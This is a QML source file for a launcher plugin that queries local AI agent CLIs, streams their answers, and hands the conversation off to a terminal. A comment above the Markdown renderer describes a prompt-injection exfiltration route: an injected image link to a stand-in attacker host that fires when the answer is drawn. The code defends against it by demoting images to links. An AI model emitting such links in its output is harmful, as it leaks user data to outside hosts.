import QtQuick
import Quickshell
import Quickshell.Io
import qs.Commons
import "ai/AiBackend.js" as AiBackend

// AI answers for the launcher: config, agent discovery and switching, the
// two generation process slots, the paced reveal and the terminal handoff.
// Owns no UI -- Menu.qml draws the chip, the agent bar and the answer from
// the state here and forwards keys to it. Everything it needs from the menu
// (the query, the state file, closing the launcher) goes through `menu`.
Item {
  id: ai

  required property var menu

  // AI answers, ported from omarchy-find (ai/*.js, MIT). A query that opens
  // with the prefix ("ai ") is a question for the configured agent instead
  // of a search: nothing leaves the machine until Enter, the answer streams
  // into the card, and Enter again continues the conversation in a terminal.
  // Config: ai.json next to state.json, falling back to the
  // Omarchy default agent. See ai/AiAdapters.js for the tool restrictions
  // every headless run is started with.
  // Next to state.json rather than in the plugin directory: an edit there
  // reloads every shell plugin, and removing the plugin would take it along.
  readonly property string aiConfigPath: ai.menu.stateDir + "/ai.json"
  readonly property string omarchyAgentPath: ai.menu.homeDir + "/.config/omarchy/defaults/agent"
  property string aiPrefix: "ai "
  // "/ai …" always; plain "ai …" only while commands work without the slash.
  readonly property string aiQueryText: {
    var text = ai.menu.filterText
    if (/^\s*\//.test(text)) return text.replace(/^\s*\//, "")
    return ai.menu.commandsWithoutSlash ? text : ""
  }
  readonly property var aiPromptOrNull: ai.menu.tabsActive ? AiBackend.matchPrefix(ai.aiQueryText, ai.aiPrefix) : null
  readonly property bool isAiMode: ai.aiPromptOrNull !== null
  readonly property string aiPromptText: ai.isAiMode ? ai.aiPromptOrNull : ""
  property var aiSession: null
  property bool aiConfigLoaded: false
  property string aiConfigWarning: ""
  property var aiConfigLastRawText: undefined
  property var aiConfigLastOmarchyAgent: undefined
  property var aiConfigPendingRaw: null
  property int aiStreamFlushMs: 16
  property int aiMaxAnswerRows: 6
  property bool aiBinaryChecked: false
  property bool aiBinaryMissing: false
  property string aiBinaryCheckedFor: ""
  property var aiPendingSpawn: null
  property int aiHandoffAttempt: 0
  property string aiHandoffError: ""
  // Which agents can be asked: the enabled adapters whose CLI is on PATH,
  // probed each time AI mode opens. In AI mode the tab bar lists these
  // instead of the tabs, Tab / Shift+Tab (or Ctrl+1..n) switches between
  // them, and the last pick is remembered in state.json ("aiAgent") -- the
  // configured agent is not always the one with usage left.
  property var aiAgents: []
  property string aiAgent: ""
  readonly property var aiAgentTabs: {
    var out = []
    var all = AiBackend.selectableAgents()
    for (var i = 0; i < all.length; i++)
      if (ai.aiAgents.indexOf(all[i].id) >= 0) out.push({ id: all[i].id, label: all[i].label, icon: "󰚩" })
    return out
  }
  readonly property int aiLineHeight: Math.round(ai.menu.scaledFont(Style.font.body) * 1.45)

  onIsAiModeChanged: {
    if (ai.isAiMode) ai.probeAiAgents()
    if (ai.isAiMode) {
      ai.aiSession = AiBackend.snapshot()
      ai.ensureAiBinaryChecked()
    } else {
      ai.aiCancel()
      ai.aiSession = null
      ai.aiHandoffError = ""
    }
  }

  // --------------------------------------------------------------------- AI
  //
  // Everything here only forwards process I/O into AiBackend and renders the
  // snapshot it hands back; the state machine, the per-agent argv and the
  // streaming pace all live in ai/*.js. Ported from omarchy-find's Find.qml,
  // whose comments explain the process-slot and handoff invariants kept here.

  // Both config sources are read through the same guarded reader as the
  // menu JSONC, on an open after either changed (FileWatch); the pair is
  // always read together, as the handoff below expects.
  function loadAiConfig() {
    if (aiConfigProc.running || aiAgentProc.running) return
    if (!aiConfigWatch.stale && !aiAgentWatch.stale) return
    aiConfigWatch.beginRead()
    aiAgentWatch.beginRead()
    aiConfigProc.command = ai.menu.readFileCommand(ai.aiConfigPath, 65536)
    aiConfigProc.running = true
  }

  function applyAiConfig(rawText, omarchyAgent) {
    var agent = String(omarchyAgent || "").trim()
    if (ai.aiConfigLoaded && rawText === ai.aiConfigLastRawText && agent === ai.aiConfigLastOmarchyAgent) return
    ai.aiConfigLastRawText = rawText
    ai.aiConfigLastOmarchyAgent = agent
    var result = AiBackend.loadConfig(rawText, agent)
    if (ai.aiAgent) AiBackend.setAgent(ai.aiAgent)
    ai.aiConfigLoaded = true
    ai.aiConfigWarning = result.warning || ""
    var cfg = AiBackend.getConfig()
    ai.aiPrefix = cfg.prefix
    ai.aiStreamFlushMs = cfg.streamFlushMs
    ai.aiMaxAnswerRows = cfg.maxAnswerRows
    if (ai.isAiMode) {
      ai.aiSession = AiBackend.snapshot()
      ai.ensureAiBinaryChecked()
    }
  }

  function probeAiAgents() {
    if (aiAgentProbe.running) return
    var all = AiBackend.selectableAgents()
    var binaries = []
    for (var i = 0; i < all.length; i++) binaries.push(all[i].binary)
    aiAgentProbe.command = ["sh", "-c",
      'for b; do command -v -- "$b" >/dev/null 2>&1 && printf "%s\\n" "$b"; done', "sh"].concat(binaries)
    aiAgentProbe.running = true
  }

  function applyAiAgentProbe(text) {
    var found = String(text || "").split("\n")
    var all = AiBackend.selectableAgents()
    var agents = []
    for (var i = 0; i < all.length; i++) if (found.indexOf(all[i].binary) >= 0) agents.push(all[i].id)
    ai.aiAgents = agents
    if (agents.length === 0) return

    // Remembered pick, else the configured agent, else the first installed.
    var wanted = [String(ai.menu.stateData.aiAgent || ""), ai.aiAgent, AiBackend.getConfig().agent]
    var pick = agents[0]
    for (var w = 0; w < wanted.length; w++) if (agents.indexOf(wanted[w]) >= 0) { pick = wanted[w]; break }
    ai.setAiAgent(pick, false)
  }

  // Switching agent drops whatever the previous one was doing: the next
  // Enter asks the new agent from scratch.
  function setAiAgent(id, remember) {
    if (ai.aiAgents.indexOf(id) < 0) return
    var changed = id !== ai.aiAgent || AiBackend.getConfig().agent !== id
    if (!AiBackend.setAgent(id)) return
    ai.aiAgent = id
    if (changed) {
      ai.aiCancel()
      ai.aiHandoffError = ""
      ai.aiBinaryChecked = false
      if (ai.isAiMode) {
        ai.aiSession = AiBackend.snapshot()
        ai.ensureAiBinaryChecked()
      }
    }
    if (remember !== false && ai.menu.stateData.aiAgent !== id) ai.menu.saveState("aiAgent", id)
  }

  function cycleAiAgent(delta) {
    var list = ai.aiAgents
    if (list.length === 0) return
    var index = list.indexOf(ai.aiAgent)
    if (index < 0) index = 0
    ai.setAiAgent(list[((index + delta) % list.length + list.length) % list.length])
  }

  function ensureAiBinaryChecked() {
    var disp = AiBackend.agentDisplay()
    if (!disp.supported) {
      ai.aiBinaryChecked = true
      ai.aiBinaryMissing = true
      return
    }
    ai.aiBinaryCheckedFor = disp.binary
    if (ai.aiBinaryChecked && aiBinaryCheck.checkingFor === disp.binary) return
    if (aiBinaryCheck.running) return
    ai.aiBinaryChecked = false
    aiBinaryCheck.checkingFor = disp.binary
    aiBinaryCheck.command = ["sh", "-c", 'command -v -- "$1" >/dev/null', "sh", disp.binary]
    aiBinaryCheck.running = true
  }

  function aiKillProcessIfRunning(proc) {
    // The output supervisor owns TERM/KILL escalation and remains alive
    // until its child group is gone. Do not race it with a detached kill.
    if (proc.running) proc.running = false
  }

  // Never touches a Process whose `running` is still true; see omarchy-find
  // (and AiBackend.pickFreeSlot) for why a stopping slot is not yet free.
  function aiFreeProc() {
    var slot = AiBackend.pickFreeSlot(aiProcA.running, aiProcB.running)
    return slot === "A" ? aiProcA : (slot === "B" ? aiProcB : null)
  }

  function aiDispatchOrQueue(generation, argv, input) {
    var proc = ai.aiFreeProc()
    if (!proc) {
      ai.aiPendingSpawn = { generation: generation, argv: argv, input: input }
      return
    }
    ai.aiPendingSpawn = null
    ai.aiSpawn(proc, generation, argv, input)
  }

  // The question goes in on stdin, written in onStarted and then closed: on
  // the command line every local user could read it from /proc, and a
  // stdin left open never reaches EOF (codex exec and pi wait on it).
  function aiSpawn(proc, generation, argv, input) {
    proc.gen = generation
    proc.input = String(input || "")
    ai.aiStartDeadline(generation)
    proc.stdinEnabled = true
    proc.command = argv
    proc.running = true
  }

  function aiTryDispatchPending() {
    if (!ai.aiPendingSpawn) return
    var proc = ai.aiFreeProc()
    if (!proc) return
    var pending = ai.aiPendingSpawn
    ai.aiPendingSpawn = null
    ai.aiSpawn(proc, pending.generation, pending.argv, pending.input)
  }

  // maxRunSeconds (ai.json, default 300): a run still going then is shown as
  // timed out and stopped like a cancel.
  function aiStartDeadline(generation) {
    aiDeadlineTimer.gen = generation
    aiDeadlineTimer.interval = AiBackend.getConfig().maxRunSeconds * 1000
    aiDeadlineTimer.restart()
  }

  function aiCancel(invalidateHandoff) {
    aiDeadlineTimer.stop()
    ai.aiPendingSpawn = null
    ai.aiKillProcessIfRunning(aiProcA)
    ai.aiKillProcessIfRunning(aiProcB)
    if (invalidateHandoff !== false) ai.aiHandoffAttempt++
    aiHandoffGrace.stop()
    AiBackend.cancel()
  }

  function aiSubmit() {
    if (!ai.isAiMode || ai.aiBinaryMissing) return
    var prompt = ai.aiPromptText.trim()
    if (prompt.length === 0) return
    ai.aiCancel()
    var result = AiBackend.beginGeneration(prompt)
    ai.aiSession = AiBackend.snapshot()
    ai.aiHandoffError = ""
    if (!result.argv) return
    ai.aiDispatchOrQueue(result.generation, result.argv, result.input)
  }

  function onAiLine(gen, line) {
    var snap = AiBackend.handleLine(gen, line)
    if (snap) ai.aiSession = snap
  }

  function onAiStderr(gen, line) {
    AiBackend.handleStderrChunk(gen, line + "\n")
  }

  function onAiExit(gen, exitCode) {
    if (aiDeadlineTimer.gen === gen) aiDeadlineTimer.stop()
    var snap = AiBackend.handleExit(gen, exitCode)
    if (snap) ai.aiSession = snap
  }

  function aiCopyAnswer() {
    if (!ai.aiSession || ai.aiSession.state === "idle" || !ai.aiSession.rawText) return
    ai.menu.copyText(ai.aiSession.rawText)
  }

  function aiPromptChangedSinceSubmit() {
    var s = ai.aiSession
    return !!(s && typeof s.prompt === "string" && s.prompt.length > 0 && ai.aiPromptText.trim() !== s.prompt)
  }

  function aiCanReask() {
    return ai.aiPromptChangedSinceSubmit() && ai.aiPromptText.trim().length > 0
  }

  function aiHandoff() {
    if (!ai.aiSession || ai.aiSession.state !== "ready" || !ai.aiSession.canHandoff) return
    if (ai.aiCanReask()) { ai.aiSubmit(); return }
    var resumeArgv = AiBackend.buildHandoffArgv()
    if (!resumeArgv) return
    var snap = AiBackend.beginHandoff()
    if (!snap) return
    ai.aiSession = snap
    ai.aiHandoffError = ""
    ai.aiHandoffAttempt++
    aiHandoffProcess.attempt = ai.aiHandoffAttempt
    aiHandoffProcess.resumeArgv = resumeArgv
    aiHandoffProcess.handled = false
    // The equals form: xdg-terminal-exec reads "--dir DIR" as a command.
    // The terminal lives on after this, and its stderr is collected for the
    // error message only: the first 16 KiB are passed on, the rest is read
    // and dropped (still read, so the terminal never blocks on a full pipe).
    aiHandoffProcess.command = ["bash", "-c", 'exec "$@" 2> >(head -c 16384 >&2; cat >/dev/null)', "bash",
      "xdg-terminal-exec", "--dir=" + ai.menu.homeDir, "--"].concat(resumeArgv)
    aiHandoffProcess.running = true
    aiHandoffGrace.restart()
  }

  // Close the launcher on behalf of the AI flow. preserveHandoffAttempt is
  // true only when a handoff itself concludes (see omarchy-find's dismiss).
  function aiDismiss(preserveHandoffAttempt) {
    ai.aiCancel(!preserveHandoffAttempt)
    ai.aiSession = AiBackend.snapshot()
    ai.menu.closeLauncher()
  }

  function aiChipText() {
    var t = ai.menu.tr
    var s = ai.aiSession
    if (!s) return t("ai.label")
    var parts = [t("ai.label"), s.agentLabel]
    if (s.modelLabel) parts.push(s.modelLabel)
    if (s.effortLabel) parts.push(t("ai.effort").arg(s.effortLabel))
    var text = parts.join(" · ")
    if (ai.aiBinaryMissing && s.supported !== false) text += " · " + t("ai.notInstalled")
    else if (s.state === "starting") text += " · " + t("ai.starting")
    else if (s.state === "running") text += " · " + (s.activity === "searching" ? t("ai.searching") : t("ai.thinking"))
    else if (s.state === "draining") text += " · " + t("ai.finishing")
    else if (s.state === "handoff") text += " · " + t("ai.openingTerminalStatus")
    else if (s.state === "error") text += " · " + t("ai.error")
    return text
  }

  // Each key stays as it is written; only what it does is translated.
  function aiFooterText() {
    var t = ai.menu.tr
    var s = ai.aiSession
    var state = s ? s.state : "idle"
    var close = " · Esc " + t("keys.close")
    var hint
    if (state === "ready") {
      if (ai.aiCanReask()) hint = "Enter " + t("keys.askNewQuestion") + close
      else hint = (s && s.canHandoff) ? "↵ " + t("keys.continueInTerminal") + " · Ctrl+C " + t("keys.copy") + close
                                      : "Ctrl+C " + t("keys.copy") + close
    } else if (state === "handoff") {
      hint = t("ai.openingTerminal")
    } else if (state === "error") {
      hint = "Enter " + t("keys.retry") + close
    } else if (state === "starting" || state === "running" || state === "draining") {
      hint = "Esc " + t("keys.cancel")
    } else if (ai.aiBinaryMissing) {
      hint = t("ai.cliNotFound") + close
    } else {
      hint = ai.aiAgents.length > 1 ? "Enter " + t("keys.ask") + " · Tab " + t("keys.switchAgent") + close
                                    : "Enter " + t("keys.ask") + close
    }
    if (ai.aiHandoffError) hint += "\n" + ai.aiHandoffError
    return hint
  }

  // The answer is rendered as Markdown, and answers are shaped by whatever
  // the agent read on the web. Rich text fetches images on its own, so an
  // injected `![](https://attacker/?q=...)` would be a request made the
  // moment it is drawn. Images are demoted to plain links and raw HTML is
  // escaped before rendering; links open only when clicked, and only http(s).
  function aiRenderable(text) {
    return AiBackend.markdownSafe(text)
  }

  function aiOpenLink(link) {
    if (/^https?:\/\//i.test(String(link || ""))) ai.menu.openUrl(String(link))
  }

  // ai.json, then the Omarchy default agent; applied once both are in. A
  // missing file reads as empty, which AiConfig treats as "use defaults".
  FileWatch { id: aiConfigWatch; path: ai.aiConfigPath }
  FileWatch { id: aiAgentWatch; path: ai.omarchyAgentPath }

  Process {
    id: aiConfigProc
    stdout: StdioCollector { id: aiConfigOut; waitForEnd: true }
    onExited: function(exitCode) {
      if (exitCode !== 0) aiConfigWatch.readFailed(exitCode)
      ai.aiConfigPendingRaw = exitCode === 0 ? String(aiConfigOut.text || "") : null
      aiAgentProc.command = ai.menu.readFileCommand(ai.omarchyAgentPath, 4096)
      aiAgentProc.running = true
    }
  }

  Process {
    id: aiAgentProc
    stdout: StdioCollector { id: aiAgentOut; waitForEnd: true }
    onExited: function(exitCode) {
      if (exitCode !== 0) aiAgentWatch.readFailed(exitCode)
      ai.applyAiConfig(ai.aiConfigPendingRaw, exitCode === 0 ? String(aiAgentOut.text || "") : "")
    }
  }

  Process {
    id: aiAgentProbe
    stdout: StdioCollector { id: aiAgentProbeOut; waitForEnd: true }
    onExited: ai.applyAiAgentProbe(aiAgentProbeOut.text)
  }

  Process {
    id: aiBinaryCheck
    property string checkingFor: ""
    onExited: function(exitCode) {
      if (aiBinaryCheck.checkingFor === ai.aiBinaryCheckedFor) {
        ai.aiBinaryMissing = exitCode !== 0
        ai.aiBinaryChecked = true
      } else {
        Qt.callLater(ai.ensureAiBinaryChecked)
      }
    }
  }

  // Two slots alternate per generation; only aiDispatchOrQueue and
  // aiTryDispatchPending may set command/running on them.
  Timer {
    id: aiDeadlineTimer
    property int gen: 0
    repeat: false
    onTriggered: {
      var snap = AiBackend.timeOut(aiDeadlineTimer.gen)
      if (!snap) return
      ai.aiSession = snap
      if (aiProcA.gen === aiDeadlineTimer.gen) ai.aiKillProcessIfRunning(aiProcA)
      if (aiProcB.gen === aiDeadlineTimer.gen) ai.aiKillProcessIfRunning(aiProcB)
    }
  }

  Process {
    id: aiProcA
    property int gen: 0
    property string input: ""
    onStarted: {
      if (aiProcA.input) aiProcA.write(aiProcA.input)
      aiProcA.input = ""
      aiProcA.stdinEnabled = false
    }
    stdout: SplitParser { onRead: function(line) { ai.onAiLine(aiProcA.gen, line) } }
    stderr: SplitParser { onRead: function(line) { ai.onAiStderr(aiProcA.gen, line) } }
    onExited: function(exitCode) {
      ai.onAiExit(aiProcA.gen, exitCode)
      Qt.callLater(ai.aiTryDispatchPending)
    }
  }

  Process {
    id: aiProcB
    property int gen: 0
    property string input: ""
    onStarted: {
      if (aiProcB.input) aiProcB.write(aiProcB.input)
      aiProcB.input = ""
      aiProcB.stdinEnabled = false
    }
    stdout: SplitParser { onRead: function(line) { ai.onAiLine(aiProcB.gen, line) } }
    stderr: SplitParser { onRead: function(line) { ai.onAiStderr(aiProcB.gen, line) } }
    onExited: function(exitCode) {
      ai.onAiExit(aiProcB.gen, exitCode)
      Qt.callLater(ai.aiTryDispatchPending)
    }
  }

  Timer {
    id: aiDrainTimer
    interval: Math.max(8, ai.aiStreamFlushMs)
    repeat: true
    running: !!(ai.aiSession && (ai.aiSession.state === "running" || ai.aiSession.state === "draining"))
    onTriggered: {
      var snap = AiBackend.tick()
      if (snap) ai.aiSession = snap
    }
  }

  Process {
    id: aiHandoffProcess
    property bool handled: true
    property int attempt: 0
    property var resumeArgv: null
    stderr: StdioCollector { id: aiHandoffStderr; waitForEnd: false }
    onExited: function(exitCode) {
      var alreadyHandled = aiHandoffProcess.handled
      aiHandoffProcess.handled = true
      aiHandoffGrace.stop()
      var superseded = aiHandoffProcess.attempt !== ai.aiHandoffAttempt
      if (exitCode === 0) {
        if (!alreadyHandled && !superseded) ai.aiDismiss()
        return
      }
      console.warn("[omarchy-menu-omni/ai] terminal handoff failed (exit " + exitCode + "): " + (aiHandoffStderr.text || "(no stderr)"))
      if (superseded) return
      if (!alreadyHandled) {
        ai.aiHandoffError = ai.menu.tr("ai.terminalFailed")
        var snap = AiBackend.cancelHandoff()
        if (snap) ai.aiSession = snap
      } else if (aiHandoffProcess.resumeArgv) {
        Quickshell.execDetached(["notify-send", "Menu AI",
          ai.menu.tr("ai.resumeManually").arg(aiHandoffProcess.resumeArgv.join(" "))])
      }
    }
  }

  // Still running after the grace window: the terminal launched.
  Timer {
    id: aiHandoffGrace
    interval: 400
    onTriggered: {
      if (aiHandoffProcess.handled) return
      aiHandoffProcess.handled = true
      if (aiHandoffProcess.attempt !== ai.aiHandoffAttempt) return
      ai.aiDismiss(true)
    }
  }
}
